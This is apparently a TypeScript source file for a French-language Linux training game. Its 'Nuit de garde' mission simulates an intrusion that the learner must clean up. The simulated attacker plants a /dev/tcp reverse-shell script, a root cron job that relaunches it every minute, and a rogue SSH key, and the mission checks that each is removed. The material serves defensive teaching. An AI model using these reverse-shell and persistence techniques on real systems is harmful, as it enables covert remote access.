    { say: 'Un serveur web envoie des pages. Combien d’octets ? La colonne 10 le dit.', cmd: `tail -n 3 ${WEB}` },
    { say: 'Je garde la taille et la page, puis je mets les plus grosses en haut.', cmd: `awk '{print $10, $7}' ${WEB} | sort -rn | head -n 3`, mark: '/catalogue.pdf' },
    { say: 'Le catalogue. Il est lourd, mais il est fait pour être téléchargé : rien d’anormal.' },
    { say: 'Je vérifie aussi ce que le site expose. Tout ce dossier est public.', cmd: 'ls -l /var/www/html', mark: 'index.html' },
    { say: 'Une page, un catalogue : rien de secret. À toi de vérifier l’autre serveur.' },
  ], { seat: 'serveur', setup: onServer((m, w) => {
    put(m, '/var/www/html/catalogue.pdf', '%PDF-1.7\n', 'admin')
    web(m, ...visitors(w, at(9, 2), 20), [at(9, 14), '203.0.113.41', '/catalogue.pdf', 200, 2481733])
  }) })],
}

const SYNC = '/usr/local/bin/.sync'
const ROOTCRON = '/var/spool/cron/crontabs/root'
const KEYS = '/home/admin/.ssh/authorized_keys'
const ROGUE = 'AAAAC3NzaC1lZDI1NTE5AAAAIQm9uam91ckNoZXJDb2xsZWd1ZURlTnVpdA'
const NIGHT = 'marine'
const invaded = night((m, w) => {
  staff(m)
  guarded(m)
  setPassword(m, 'nina', NIGHT)
  const [a, b] = foes(w)
  const d = dice(w)
  const [start, n] = [at(2, d(5, 45), d(0, 59)), d(30, 70)]
  const inAt = start + n * 2 + 1
  auth(m, ...burst(b, at(0, 31, 9), d(6, 14), 'root', 'test'), ...burst(a, start, n, 'admin', 'nina', 'root'), [inAt, entered('nina', a)],
    [inAt + 40, ran('nina', '/usr/bin/crontab -e')], [inAt + 95, ran('nina', `/usr/bin/nano ${KEYS}`)])
  put(m, SYNC, `#!/bin/bash\nbash -i >& /dev/tcp/${a}/443 0>&1\n`, 'root', 0o755)
  put(m, ROOTCRON, `0 4 * * * /usr/local/bin/sauvegarde\n* * * * * ${SYNC}\n`, 'root', 0o600)
  put(m, '/usr/local/bin/sauvegarde', '#!/bin/bash\ntar -czf /srv/sauvegarde.tar.gz /srv/partage\n', 'root', 0o755)
  put(m, KEYS, `${readRoot(m, KEYS)}ssh-ed25519 ${ROGUE} root@kali\n`, 'admin', 0o600)
  m.procs!.push({ pid: 2000 + d(120, 870), user: 'root', cpu: 0.2, mem: 0.3, cmd: SYNC, from: ROOTCRON, to: `${a}:443` })
})
/** L'intrus essaie de revenir par chaque chemin qu'il a préparé. Renvoie le premier qui marche, ou ce que la défense a cassé. */
function comeback(w: World): string | null {
  const m = server(w)
  const [foe] = foes(w)
  const mine = readRoot(w.net.hosts!.poste!, '/home/tech/.ssh/id_ed25519.pub')
  const tasks = readRoot(m, ROOTCRON).split('\n').filter((l) => !l.trim().startsWith('#'))
  if (tasks.some((l) => l.includes(SYNC)) && isOn(m, 'cron')) return 'Tu m’as peut-être arrêté, mais cron me relance chaque minute.'
  if (processes(m).some((p) => p.to)) return 'Mon programme tourne encore : je suis toujours connecté à ton serveur.'
  if (readRoot(m, KEYS).split('\n').some((l) => !l.startsWith('#') && l.includes(ROGUE))) return 'Pas besoin de mot de passe : j’ai laissé ma clé SSH chez admin.'
  if (knows(m, 'nina', NIGHT) && passwordAllowed(m, 'nina')) return 'Le compte nina, le même mot de passe : me revoilà.'
  if (allowed(m, foe, 22) || allowed(m, foe, 80)) return 'Mon adresse passe toujours. Je recommence, avec une autre liste.'
  if (!allowed(m, me(w), 22) || !isOn(m, 'ssh') || !trusts(m, 'admin', mine)) return 'L’intrus est dehors, mais toi aussi : ton poste n’entre plus en SSH.'
  if (!openPorts(w.net, 'serveur').includes(80) || !allowed(m, '203.0.113.41', 80)) return 'L’intrus est dehors, mais les clients aussi : le site ne répond plus.'
  if (!tasks.some((l) => l.includes('sauvegarde'))) return 'Tu as aussi effacé la sauvegarde de 4 h : remets sa ligne avec sudo crontab -e.'
  return null
}
export const nuitDeGarde: Mission = {
  id: 'nuit-de-garde',
  title: 'Nuit de garde',
  boss: true,
  xp: 280,
  server: true,
  build: (seed) => office(seed),
  setup: invaded,
  steps: [
    {
      seat: 'serveur',
      say: 'Défi. Trois heures du matin : quelqu’un est entré sur le serveur, et tu es seul de garde.',
      goal: 'Trouve tout ce qu’il a laissé et ferme chaque retour, puis passe la main. Chaque oubli coûte 5 XP.',
      hints: [
        'Dans l’ordre : le journal, le compte volé, cron, les programmes, les clés, son adresse.',
        'Regarde avec `sudo tail /var/log/auth.log`, `sudo crontab -l`, `sudo ss -tnp` et `cat ~/.ssh/authorized_keys`.',
        'Efface sa ligne (`sudo crontab -e`) et sa clé kali, puis kill, `sudo passwd -l nina`, et ufw insert 1.',
      ],
      expects: 'disk',
      action: 'Passer la main',
      miss: 5,
      check: (a, w) => (a.kind === 'disk' ? comeback(w) : null),
      solution: (w) => ({ kind: 'disk', server: server(w) }),
      solve: (w) => [
        'sudo passwd -l nina', 'sudo crontab -e', { path: ROOTCRON, edit: (t) => t.replace(`* * * * * ${SYNC}\n`, '') }, `sudo kill ${processes(server(w)).find((p) => p.to)?.pid}`,
        `nano ${KEYS}`, { path: KEYS, edit: (t) => t.replace(/.*kali\n/, '') }, `sudo ufw insert 1 deny from ${foes(w)[0]}`,
      ],
    },
    find({
      seat: 'serveur',
      say: 'Plus aucun retour possible. Au matin, la direction veut des faits.',
      goal: 'À quelle heure est-il entré ?',
      hints: ['Le journal n’a pas bougé.', 'Cherche Accepted, avec son adresse.', 'Tape `sudo grep \'Accepted password for nina\' /var/log/auth.log`, et recopie l’heure.'],
      solve: () => [`sudo grep 'Accepted password for nina' ${AUTH}`],
      value: (w) => hourOf(linesOf(server(w), AUTH, 'Accepted password for nina')[0] ?? ''),
      wrong: 'La ligne Accepted du compte nina : l’heure est au début.',
    }),
    pick({
      say: 'La cause : un mot de passe faible, et autant d’essais qu’il voulait.',
      goal: 'Quelle mesure proposes-tu en premier ?',
      among: [['Changer de mot de passe chaque mois', 'marine1, marine2… Les gens n’en changent presque rien.'], ['Les clés SSH, et fail2ban', null], ['Un serveur plus puissant', 'Il aurait essayé encore plus vite.']],
      hints: ['Attaque les deux causes à la fois.', 'Plus de mot de passe à deviner, et un videur pour les bavards.', 'Clés SSH et fail2ban : tu sais déjà faire les deux.'],
    }),
  ],
  recap: [
    { term: 'Journal d’abord', text: 'qui, quand, par où' },
    { term: 'Chaque retour', text: 'compte, clé, cron, programme, adresse' },
    { term: 'Et après', text: 'corriger la cause, sinon il revient' },
  ],
  practice: 'sudo ss -tnp ; sudo crontab -l ; cat ~/.ssh/authorized_keys',
  demos: [demo(1411, () => [
    { say: 'Pour repérer l’anormal, il faut connaître le normal. Voici un serveur sain, endroit par endroit.', cmd: 'last | head -n 4', mark: 'admin' },
    { say: 'Les tâches de root. Une seule, claire : la sauvegarde de 4 h.', cmd: 'sudo crontab -l', mark: '/usr/local/bin/sauvegarde' },
    { say: 'Les conversations en cours. Aucune ne part vers Internet.', cmd: 'sudo ss -tnp' },
    { say: 'Les clés d’admin. Une seule, celle de ton poste.', cmd: 'cat ~/.ssh/authorized_keys', mark: 'tech@quai9' },
    { say: 'Pour changer une tâche sans tout effacer : -e ouvre la liste dans nano.', cmd: 'sudo crontab -e', edit: { path: ROOTCRON } },
    { say: 'Sur ton serveur, chaque différence avec celui-ci compte. À toi de les trouver.', table: [['Endroit', 'Commande'], ['connexions', 'last'], ['tâches', 'crontab -l'], ['programmes', 'ss -tnp'], ['clés', 'authorized_keys']] },
  ], { seat: 'serveur', setup: night((m, w) => {
    staff(m)
    guarded(m)
    auth(m, ...morning(w), [at(7, 30, 2), entered('admin', me(w), 'publickey')])
    put(m, ROOTCRON, '0 4 * * * /usr/local/bin/sauvegarde\n', 'root', 0o600)
  }) })],
}
